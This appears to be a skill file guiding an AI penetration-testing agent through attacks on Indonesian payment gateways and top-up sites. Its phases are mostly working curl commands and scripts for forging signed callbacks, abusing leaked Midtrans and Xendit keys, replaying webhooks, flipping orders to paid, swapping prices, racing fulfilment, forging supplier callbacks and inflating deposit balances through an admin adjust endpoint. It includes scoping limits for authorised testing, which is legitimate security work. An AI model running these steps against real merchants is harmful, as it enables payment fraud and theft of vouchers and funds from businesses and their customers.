---
name: payment-gateway
description: "Invoke skill when the engagement authorizes testing of a payment integration: Indonesian gateway callbacks (DOKU SNAP, Midtrans, Xendit, Tripay, Tokopay, Digiflazz), signature-scheme identification and forgery, SNAP token flow, invoice lifecycle abuse, webhook replay, callback-to-credit proof, and the digital-goods top-up order path for sites with no callback at all — status-set approval, proof-of-transfer approval, SKU/price swap, fulfilment race, direct voucher endpoint, kode unik reconciliation collisions, supplier/H2H callback forgery, and deposit-ledger abuse."
---

# Payment Gateway and Webhook Forgery

Companion to `business-logic` and `api-security`. Standing finding quality gates apply — a forged callback is a finding only when the server acts on it (balance credited, order fulfilled, invoice marked paid), and that action is captured in a response.

Two shapes, and the first branch you take depends on which one the target is:

1. **Gateway-mediated** — a real provider (DOKU, Midtrans, Xendit, Tripay, Tokopay, Digiflazz, Nicepay, iPay88, Faspay, Duitku) sends a signed callback. Go to Phase 0 → Phase 1 → Phase 2, forge the signature.
2. **Order-mediated** — digital goods (Steam Wallet, Google Play, ML diamonds, pulsa, PPOB) where a human approves a transfer. Nothing is signed, so there is nothing to forge. Go straight to **Phase 2b**; Phase 0–2 will find nothing and cost a run.

Decide with one request, not a guess: `curl -s "$BASE/api/products" | head -c 200`. A catalogue of voucher denominations plus an admin approval state means branch 2.

## Boundaries

- Smallest denomination available. Most Indonesian gateways support sandbox keys; if the target is in production, use the minimum nominal (Rp1.000 or the lowest product) and never a real card.
- Every forged callback gets recorded before/after: balance, order state, fulfilment record. Restore where the app has a cancel/void path.
- Do not spend money you did not create. A credit you forged is the proof; a real transfer is out of scope.
- Callbacks are usually unauthenticated endpoints. Sending one is a request, not a DoS: one per test, with the target's own order id.

## Phase 0 — Identify the provider and capture the genuine article

The target's own integration tells you the scheme; guessing burns steps.

```bash
# who is the gateway?
curl -s https://target/api/... -D- -o /dev/null | grep -iE 'server|via|x-'
grep -rhoaE '(doku|jokul|midtrans|xendit|tripay|tokopay|digiflazz|nicepay|iPay88|faspay|duitku|oy)' recon/js/*.js | sort | uniq -c | sort -rn | head
grep -rhoaE '"/[a-z0-9/_.-]*(callback|webhook|notif|notify|return|settle|invoice|charge)[a-z0-9/_.-]*"' recon/js/*.js | sort -u
```

Then get one **real** callback body. Three ways, in order of preference:

1. Ask the platform for a test/sandbox transaction (lowest nominal), then read the callback from the app's own logs or the endpoint's response difference.
2. The integration's own retry endpoint: most apps expose `POST /api/payment/retry` or a "cek status" button that re-fetches from the gateway — the response body is the parsed callback.
3. Fire your own lowest-nominal invoice, pay it in the gateway's sandbox, capture the callback.

Record: raw body bytes, every header, the endpoint path, and the exact HTTP method. Everything in Phase 1 depends on the **raw bytes**, not on the JSON re-serialised by your tool.

```bash
curl -s -X POST 'https://target/api/payment/callback' \
  -H 'Content-Type: application/json' --data-binary @cb.json -D cb.hdr -o cb.res
xxd cb.json | head -5   # whitespace and key order matter to the signature
```

## Phase 1 — Identify the signature scheme

Never trust the docs when a captured sample exists: implementations drift, and half the sites in this class compute the signature differently from the provider's own example.

```bash
python3 scripts/pgsig.py identify --body cb.json --headers cb.hdr \
  --secret "$MERCHANT_SECRET" --secret "$SERVER_KEY" --secret "$PRIVATE_KEY"
```

The harness recomputes the observed header over ~40 constructions — HMAC-SHA1/256/384/512, plain SHA/MD5, over the raw body / minified body / sorted query string / concatenated fields, with and without a `sha256=`/`sha1=` prefix, hex vs base64 — and prints which one matches. A match names the scheme and the secret; no match means the secret is wrong, the body was re-serialised, or the signature covers a timestamp you did not capture.

If no secret is known yet, Phase 3 of `api-recon` (JS deep review) is where it comes from: `js_deep.py` scores string literals by entropy and flags HMAC call sites together with their key argument.

## Phase 2 — Forge

### 2a. SNAP (BI standard: DOKU SNAP, and any `/api/v1.0/...` gateway)

SNAP has two different algorithms and they are not interchangeable.

**B2B access token — asymmetric (SHA256withRSA):**

```
stringToSign = clientKey + "|" + X-TIMESTAMP
POST /api/v1.0/access-token/b2b
body: {"grantType":"client_credentials"}
X-CLIENT-KEY: <clientKey>
X-SIGNATURE: base64(RSA-SHA256(privateKeyPEM, stringToSign))
```

**Every other transaction — symmetric (HMAC-SHA512):**

```
stringToSign = HTTPMethod + ":" + EndpointPath + ":" + AccessToken + ":" +
               Lowercase(HexEncode(SHA-256(minify(RequestBody)))) + ":" + X-TIMESTAMP
X-SIGNATURE  = base64(HMAC-SHA512(clientSecret, stringToSign))
```

Rules that decide whether the forgery lands:

- `EndpointPath` is the **path only**, no host, no query string.
- The body hash is over the **minified** JSON. A body your HTTP client re-serialised with spaces produces a different hash and a 401.
- `X-TIMESTAMP` is ISO-8601 with the `+07:00` offset (`2026-12-12T12:00:00+07:00`). Most implementations accept ±5 minutes; a stale token is a 401, not a rejection of the payload.
- Headers: `X-PARTNER-ID`, `X-EXTERNAL-ID` (unique per request), `CHANNEL-ID`, `Authorization: Bearer <accessToken>`.

```bash
python3 scripts/pgsig.py snap --method POST --path /api/v1.0/debit/status \
  --body cb.json --token "$ACCESS_TOKEN" --client-secret "$SECRET" --timestamp now
```

### 2b. Body HMAC (Tripay, Digiflazz, most custom integrations)

```
Tripay:     X-Callback-Signature = hex(HMAC-SHA256(raw_body, privateKey))
Digiflazz:  X-Hub-Signature      = "sha1=" + hex(HMAC-SHA1(raw_body, secret))
```

Both cover the **raw request body**. If the app parses the body first and re-encodes it to verify, the signature is bound to the parser's output — send the bytes the parser would emit, or you find a canonicalisation mismatch that is itself worth a note.

### 2c. Static token compare (Xendit, many local gateways)

The callback carries a shared secret in a header (`x-callback-token`) and the app compares it to config. No body binding at all.

Test order:
1. Header absent → if processed, the check is conditional on a config flag.
2. Header present but wrong → if processed, the check is not implemented.
3. Correct header, **body you wrote** → this is the finding: any actor who learns the token (leaked in a JS bundle, a public repo, a support screenshot) can settle any invoice.
4. Byte-compare oracle: a token compared with `==` in PHP or a short-circuiting loop leaks a prefix via timing. Measure 200 samples per position, take the median, look for a step.

### 2d. Basic auth with the server key (Midtrans)

```
Authorization: Basic base64(serverKey + ":")
POST /snap/v1/transactions      # create
GET  /v2/<order_id>/status      # read
POST /v2/<order_id>/cancel      # state change
```

If the server key is in a JS bundle or a public repo, the whole merchant account is yours: create invoices, read other customers' transactions by `order_id`, cancel their payments. `GET /v2/*/status` is the highest-yield read — it takes an order id, which is frequently sequential or a timestamp.

Notification side, when the server key is known:

```
signature_key = SHA512(order_id + status_code + gross_amount + server_key)
```

with `status_code` and `gross_amount` taken from the callback body. `gross_amount` is a string with two decimals (`"1000.00"`). This is the classic forgery: a leaked server key lets you settle any order.

## Phase 2b — Digital-goods top-up sites: no callback to forge

A Steam Wallet / Google Play / ML diamond / PPOB site frequently has **no gateway callback at all**. The order is created, a human transfers, an admin approves, and the code is handed out. Forging a signature is impossible because nothing is signed; the surface moves to the order→fulfilment path. Recognise the class first:

```bash
# the catalogue is denominated in codes, not in products shipped
curl -s "$BASE/api/products" | jq -r '.[]|.name' | grep -iE 'wallet|voucher|diamond|uc|gplay|steam|pulsa|token'
# order states are Indonesian and human-driven
curl -s -H "Authorization: Bearer $U" "$BASE/api/orders" | jq -r '.[].status' | sort -u
#  -> menunggu pembayaran | menunggu konfirmasi | diproses | sukses | gagal
```

`menunggu konfirmasi` is the tell: a human approves, which means an endpoint exists that flips the order without a payment. That endpoint is the target, not the gateway. Test in this order — each step assumes the previous found nothing:

**2b.1 — Order status set from the client.** The approval action is an API call, and its authorization is often "logged in", not "admin".

```bash
for p in "/api/orders/$OID/confirm" "/api/order/$OID/confirm" "/api/orders/$OID/approve" \
         "/api/orders/$OID/paid" "/api/transaction/$OID/verify"; do
  curl -s -o /dev/null -w "%{http_code} $p\n" -X POST "$BASE$p" -H "Authorization: Bearer $U"
done
# and the field version, which mass assignment usually wins on
curl -s -X PATCH "$BASE/api/orders/$OID" -H "Authorization: Bearer $U" \
  -H 'Content-Type: application/json' -d '{"status":"sukses"}'
curl -s -X PATCH "$BASE/api/orders/$OID" -H "Authorization: Bearer $U" \
  -H 'Content-Type: application/json' -d '{"payment_status":"paid","paid_at":"2026-01-01T00:00:00Z"}'
```

A `200` alone proves nothing — re-read the order and the fulfilment record. The proof is the **code that was not paid for**.

**2b.2 — Proof-of-transfer upload is the only gate.** The common variant: the user uploads a transfer receipt image, the server stores it, an admin clicks approve. The upload response sometimes returns the admin's approval token or the receipt id is guessable, and the approval endpoint takes the receipt id without checking who uploaded it.

```bash
curl -s -X POST "$BASE/api/payment/proof" -H "Authorization: Bearer $U" -F "file=@any.png" -F "order_id=$OID"
# then approve as the same, low-privilege user
curl -s -X POST "$BASE/api/payment/proof/$RECEIPT_ID/approve" -H "Authorization: Bearer $U"
```

**2b.3 — SKU and price swap.** Two fields describe the same thing; the server trusts the wrong one. Take the cheapest item id and the most expensive item id, then cross them.

```bash
curl -s -X POST "$BASE/api/checkout" -H "Authorization: Bearer $U" -H 'Content-Type: application/json' \
  -d '{"product_id":"<steam_wallet_120k>","item_id":"<steam_wallet_12k>","price":12000,"qty":1}'
# then read the order to see which field won:
curl -s -H "Authorization: Bearer $U" "$BASE/api/orders/$OID" | jq '{product,item,price,total}'
```

Delivered product ≠ billed product is the finding; the response body showing both is the evidence.

**2b.4 — Fulfilment race.** One payment, concurrent confirms. The unique index on the fulfilment row is what decides this, not the application code.

```bash
for i in $(seq 1 12); do
  curl -s -X POST "$BASE/api/orders/$OID/confirm" -H "Authorization: Bearer $U" -o "race.$i" &
done; wait
grep -hoE '(code|voucher|serial)"?\s*:\s*"[A-Z0-9-]{6,}' race.* | sort -u | wc -l
```

Distinct codes > 1 from a single payment is the measurement. Record the paid amount once and the code count.

**2b.5 — Direct code endpoint.** The code is a row; the row is sometimes readable by id.

```bash
for id in 1 2 3 100 1000; do
  curl -s -o /dev/null -w "%{http_code} %{size_download} /api/vouchers/$id\n" -H "Authorization: Bearer $U" "$BASE/api/vouchers/$id"
done
curl -s -H "Authorization: Bearer $U" "$BASE/api/vouchers/generate" | head -c 300
```

`/generate` reachable without an admin role is the same class as 2b.1, one step earlier: no order at all.

**2b.6 — Unique-code reconciliation (the signature bug of this class).** Indonesian manual transfer does not use a reference number. The order total is `product_price + kode_unik`, where `kode_unik` is a 3–4 digit random value (often a few hundred up to ~999) whose **only job is to identify the payer** in a shared bank statement. The admin, or a cron, matches an incoming credit by exact amount. Three things break:

| Test | What it proves | How to measure |
|---|---|---|
| Two orders in the same nominal window get the same `kode_unik` | No uniqueness constraint; one payment can match two orders | Create 20 orders of one product, count distinct `total` — collisions mean one credit matches both |
| Credit matching is `>=` or `between`, not `=` | An underpaid transfer still auto-approves | Inspect total for two orders; overpay one by a few hundred into the other's window |
| `kode_unik` is client-supplied at order create | Set it to `0` (pay the round price) or negative (total < price) | `POST /api/orders` with `{"product_id":X,"kode_unik":0}` then re-read `total` |
| Matching is by amount only, not by sender name / account | Anyone's transfer credits your order | Pay a second account's order amount into the first; the first flips |

The measurement is always monetary and exact: order total before/after, gateway/bank-side amount actually sent, and the resulting order state. Never assert "kode unik is predictable" — assert "3 of 20 orders shared a total, and one Rp1.000 transfer flipped both".

```bash
# collision probe — twenty orders, distinct totals counted, money parsed correctly
python3 scripts/topup.py collisions --base "$BASE" --token "$U" --product "$PID" -n 20
#  -> {"orders":20,"distinct_totals":18,"duplicate_totals":{"10050":2},"kode_deltas":[50,125,777]}

# client-supplied kode_unik / price: does the server echo it back?
python3 scripts/topup.py probe --base "$BASE" --token "$U" --product "$PID" --kode 0
python3 scripts/topup.py probe --base "$BASE" --token "$U" --product "$PID" --price 1000

# snapshot the order, run a probe, diff: the state flip is the evidence
python3 scripts/topup.py diff --base "$BASE" --token "$U" --order 8412 > before.json
#   ... send the probe ...
python3 scripts/topup.py diff --base "$BASE" --token "$U" --order 8412 --state before.json
```

`collisions` parses rupiah the way the sites actually emit it (`1.234`, `Rp 12.500`, float), because a string compare on `10050` vs `10.050` reports a fake collision. `duplicate_totals` non-empty is the bug; `distinct_totals == orders` is a real negative result worth recording — not "probe did not run". `topup.py selfcheck` runs the parsing and counting assertions offline, no network.

**2b.7 — The supplier is the real trust boundary.** A top-up site is a reseller: it takes your money and calls Digiflazz / VIP Reseller / Tokopay `POST /api/v1/transaction` with *its own* API key, forwarding the customer's `customer_no` (game id, phone number). The supplier callback comes back and the site marks the order delivered. Two failure modes, both high-yield:

- **The supplier callback is unauthenticated.** Some integrations accept `POST /api/supplier/callback` with a plain body (`{"ref_id":"...","status":"sukses"}`) and no HMAC. That is the same forgery as branch 1 but the signature scheme is the reseller's own, not a documented provider — derive it with `pgsig.py identify`, or find none and forge plainly. Test the endpoint names the site's own bundle reveals: `callback`, `webhook`, `h2h`, `supplier`, `digiflazz`, `vip`.
- **The site passes `customer_no` straight through.** If the site's own validation is thin, the supplier performs the top-up on an account number the site never verified. Test with a `customer_no` belonging to your own second account and read whether the supplier-side balance or the site order moves.

```bash
grep -rhoaE '"/[a-z0-9/_.-]*(h2h|supplier|digiflazz|vip|callback|webhook)[a-z0-9/_.-]*"' recon/js/*.js | sort -u
curl -s -X POST "$BASE/api/supplier/callback" -H 'Content-Type: application/json' \
  -d '{"ref_id":"'"$REF"'","status":"sukses","data":{"sn":"TEST"}}'
curl -s -H "Authorization: Bearer $U" "$BASE/api/orders/$OID" | jq '{status,sn,delivered_at}'
```

Order flipping to `sukses` with no supplier traffic is the finding; a `200` response alone is not.

**2b.8 — Balance / deposit ledger, not order.** Reseller-shaped sites (and any site with a "deposit" tab) keep a prepaid balance. The order path is not the money path; the deposit path is.

| Test | Gain when |
|---|---|
| Concurrent `POST /api/deposit` with the same payment proof | Balance credited twice |
| Deposit with `amount` from the body, not from the invoice | Deposit Rp10.000, claim Rp1.000.000 |
| Withdraw to a bank account not owned by the account | Cash out |
| Transfer balance to self, then to a second account | Ledger nets, balance grows |
| Refund a deposit after spending it | Negative balance usable |
| Admin-only `adjust`/`topup`/`saldo` endpoint reachable by a user | Free balance |

This last row is the one that repeats: `POST /api/admin/balance/adjust` with `{"user_id":<self>,"amount":999999}` returning `200`, then `GET /api/wallet` showing the new figure. If the endpoint exists at all under a non-admin session, that is the whole engagement.

Measure it in one command, balance before and after around a single deposit:

```bash
python3 scripts/topup.py ledger --base "$BASE" --token "$U" \
  --deposit-path /api/deposit --wallet-path /api/wallet --amount 10000
#  -> {"balance_before":0,"balance_after":10000,"delta":10000,
#      "credited_beyond_amount":false}
```

`credited_beyond_amount: true` with `delta` larger than the amount sent is the finding. Reuse one receipt id for the concurrency variant: `--proof <receipt_id>` twice, then read the delta — that is the double credit, measured, not inferred.

**Exit capability for this branch.** Once any of 2b.1–2b.8 lands, record it before moving on — the code that a later intent reuses:

```
record_capability status=held verified=true verb="deliver" object="code"
   evidence="POST /api/orders/8412/confirm -> 200; GET /api/orders/8412 -> voucher_code=STEAM-XXXX, paid=false"
```

That capability is what releases the *next* lane intent (mass enumeration of 2b.5 across all ids, or a second-account IDOR on the same endpoint). Without it the next intent stays blocked by the lane gate, which is the intended behaviour.

## Phase 3 — Invoice lifecycle abuse

The callback is one door; the invoice state machine is another.

| Test | What it proves |
|---|---|
| Create invoice with `amount` in the body different from the product price | Server-trusted price |
| Create with negative / zero / `0.01` amount | Credit instead of debit, or a rounding gain |
| Re-use an invoice id from another account in `GET /status` | BOLA on the payment resource |
| Mark an expired invoice paid | Expiry is cosmetic |
| Pay, refund, pay again | Double fulfilment |
| Cancel after fulfilment | Goods delivered, money back |
| Replay the genuine callback twice | No idempotency key |
| Send `status=settlement` before any payment exists | Callback trusted without a gateway re-query |

The strongest finding in this class is a **missing server-side re-query**: the app takes `transaction_status` from the body and never calls the gateway to confirm. Test it by sending a settlement callback for an invoice that the gateway still shows as `pending` — then read the gateway status yourself and show the disagreement.

## Phase 4 — Replay and timing

- Replay window: send the same signed callback 2, 30, 300 seconds later. A scheme with a timestamp but no nonce store accepts all three.
- Idempotency: two identical callbacks → one credit or two. Two is the finding; capture both balance readings.
- Timestamp forgery: if the server does not validate `X-TIMESTAMP`, an old captured callback with a fresh signature over the old body still lands. If it does validate, try a timestamp 4 minutes old and 6 minutes old to find the tolerance edge.
- `X-EXTERNAL-ID` reuse: many implementations treat it as an idempotency key. Reusing the genuine one while changing the body tests whether the key or the body wins.

## Phase 5 — Prove the impact

The callback returning 200 is not the finding. The finding is the state change:

```bash
# before
curl -s -H "Authorization: Bearer $U" https://target/api/wallet/balance
# forge
curl -s -X POST https://target/api/payment/callback -H 'X-Callback-Signature: ...' --data-binary @forged.json
# after
curl -s -H "Authorization: Bearer $U" https://target/api/wallet/balance
# and the gateway's own view, to show they disagree
curl -s -X POST https://api.sandbox.gateway/v2/$ORDER/status -H "Authorization: Basic $KEY"
```

Record: invoice id, order id, amount, balance before/after, gateway status vs app status, and the number of forged callbacks accepted out of those sent.

## Provider quick matrix

| Provider | Callback signature | Token / auth | Highest-yield bug |
|---|---|---|---|
| DOKU SNAP | HMAC-SHA512 over `method:path:token:bodyhash:timestamp` | RSA-SHA256 B2B token | timestamp not validated, body not re-queried |
| DOKU Jokul (legacy) | shared `security` field, scheme varies — derive with `identify` | Basic `base64(key:)` | security field computed over unminified body |
| Midtrans | `SHA512(order_id+status_code+gross_amount+server_key)` | Basic `base64(server_key:)` | server key in bundle → settle anything |
| Xendit | static `x-callback-token` header, no body binding | Basic `base64(api_key:)` | token leak = settle anything; token compare timing |
| Tripay | `hex(HMAC-SHA256(raw_body, privateKey))` | `Authorization: Bearer <apiKey>` | `==` compare on the signature |
| Tokopay | concatenated-secret hash, order varies — derive with `identify` | signature in body | replay, no amount check |
| Digiflazz | `X-Hub-Signature: sha1=hex(HMAC-SHA1(raw_body, secret))` | `sign = md5(username+apiKey+"deposit")` | replay, status trusted from body |

When the row says "derive", `pgsig.py identify` against one captured callback settles it in a single run — do not read the docs and hope.

## Worker checklist

- [ ] **Branch chosen first**: gateway-mediated vs order-mediated, decided from the product catalogue and the order states — not assumed
- [ ] Provider identified from the bundle, not guessed (branch 1)
- [ ] One genuine callback captured as raw bytes plus headers (branch 1)
- [ ] Scheme identified by recomputation, with the matching construction named (branch 1)
- [ ] Forgery sent with the target's own order id, smallest nominal (branch 1)
- [ ] Before/after state captured from an authenticated endpoint
- [ ] Gateway's own status captured to show the disagreement (branch 1)
- [ ] Accepted / sent ratio recorded
- [ ] Branch 2: approval endpoint found by trying confirm/approve/paid/verify on the target's own order id, plus the PATCH status variant
- [ ] Branch 2: proof-of-transfer upload and its approve path tried from the same low-privilege account
- [ ] Branch 2: SKU/price cross-pair sent, and the order re-read to see which field won
- [ ] Branch 2: fulfilment race run (12 concurrent confirms) and distinct code count measured
- [ ] Branch 2: direct voucher/code endpoint reached without an admin role
- [ ] Branch 2: kode_unik collision probed (20 orders, distinct totals counted) and the matching rule identified as `=` vs `>=` vs range
- [ ] Branch 2: kode_unik/unique_code sent from the client at create time; total re-read to see whether the server accepted it
- [ ] Branch 2: supplier/H2H callback endpoint found and forged (ref_id + status=sukses); order state re-read, not just the status code
- [ ] Branch 2: customer_no passed through to the supplier without site-side validation
- [ ] Branch 2: deposit/balance path tested separately from the order path — concurrent deposit, client-supplied amount, admin adjust/topup/saldo under a non-admin session
- [ ] `record_capability` written the moment a code exists without payment — the next lane intent consumes it
- [ ] One fact per distinct defect; `report_finding` only after the state changed

## Penetration testing checklist

- [ ] Callback endpoint enumerated (payment, topup, ppob, deposit, settlement, retry, cek-status)
- [ ] Signature scheme identified against a real sample
- [ ] Every provider-specific construction tried: SNAP symmetric, SNAP B2B RSA, body HMAC, static token, Basic server key
- [ ] Body canonicalisation (minified vs pretty, key order) tested both ways
- [ ] Timestamp tolerance and nonce/replay behaviour measured
- [ ] Idempotency tested with a duplicate genuine callback
- [ ] Invoice amount/status fields coerced (negative, zero, foreign order id)
- [ ] Expired/cancelled invoice marked paid
- [ ] Server-side re-query absence proven by the app/gateway status disagreement
- [ ] Secret source recorded (bundle path, line, or repo URL)
- [ ] Order-mediated: approval endpoint enumerated under a non-admin session; state re-read after every 200
- [ ] Order-mediated: kode_unik collision + matching-rule + client-supplied probes, all measured in rupiah
- [ ] Order-mediated: supplier/H2H callback forged with ref_id + status; order state re-read
- [ ] Order-mediated: customer_no forwarded to the supplier unvalidated
- [ ] Order-mediated: deposit/balance ledger tested separately (concurrent, client amount, admin adjust)
- [ ] Money moved quantified: orders flipped vs orders created, rupiah credited, codes delivered
